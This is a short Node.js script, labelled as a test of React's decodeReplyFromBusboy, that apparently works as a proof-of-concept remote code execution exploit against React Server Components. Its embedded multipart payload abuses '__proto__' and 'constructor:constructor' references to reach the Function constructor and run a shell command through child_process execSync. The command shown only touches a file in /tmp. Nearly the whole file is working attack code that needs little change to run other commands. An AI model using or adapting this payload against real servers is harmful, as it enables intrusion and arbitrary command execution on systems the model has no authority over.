// Test file for decodeReplyFromBusboy function
const { decodeReplyFromBusboy, createTemporaryReferenceSet } = require('react-server-dom-turbopack/server');
const Busboy = require('busboy');
const { Readable } = require('stream');

async function testDecodeReplyFromBusboy() {
  console.log('Testing decodeReplyFromBusboy function...');
  
  try {
    // Initialize boundActionArguments array
    let boundActionArguments = [];
    
    // Create server module map (empty for testing)
    const serverModuleMap = null;
    
    // Create temporary references
    const temporaryReferences = createTemporaryReferenceSet();
    
    // Payload directly embedded
    const payload = `------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{
    "then": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
	  "a": [],
    "value": "{\\"then\\":\\"$B1337\\"}",
    "_response": {
        "_prefix": "var res=process.mainModule.require('child_process').execSync('touch /tmp/x1338').toString();",
        "_chunks":"$1:__proto__:a",
        "_formData": {
            "get": "$1:constructor:constructor"
        }
    }
}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--`;
    
    // Convert LF to CRLF (multipart/form-data requires CRLF)
    const body = payload.replace(/\r?\n/g, '\r\n');
    
    // Extract boundary
    const boundary = '----WebKitFormBoundaryx8jO2oVc6SWP3Sad';
    
    console.log('Boundary:', boundary);
    console.log('Body length:', body.length);
    
    // Create a readable stream from the body
    const stream = Readable.from([body]);
    
    // Create busboy instance
    const busboy = Busboy({
      headers: {
        'content-type': `multipart/form-data; boundary=${boundary}`
      }
    });

    // Pipe the stream to busboy first
    stream.pipe(busboy);
    
    // Mimic the actual function call with serverModuleMap and temporaryReferences
    boundActionArguments = await decodeReplyFromBusboy(
      busboy,
      serverModuleMap,
      { temporaryReferences }
    );

    console.log('Success! boundActionArguments:', boundActionArguments);
  } catch (error) {
    console.error('Error:', error.message);
    console.error('Stack:', error.stack);
  }
}

testDecodeReplyFromBusboy();
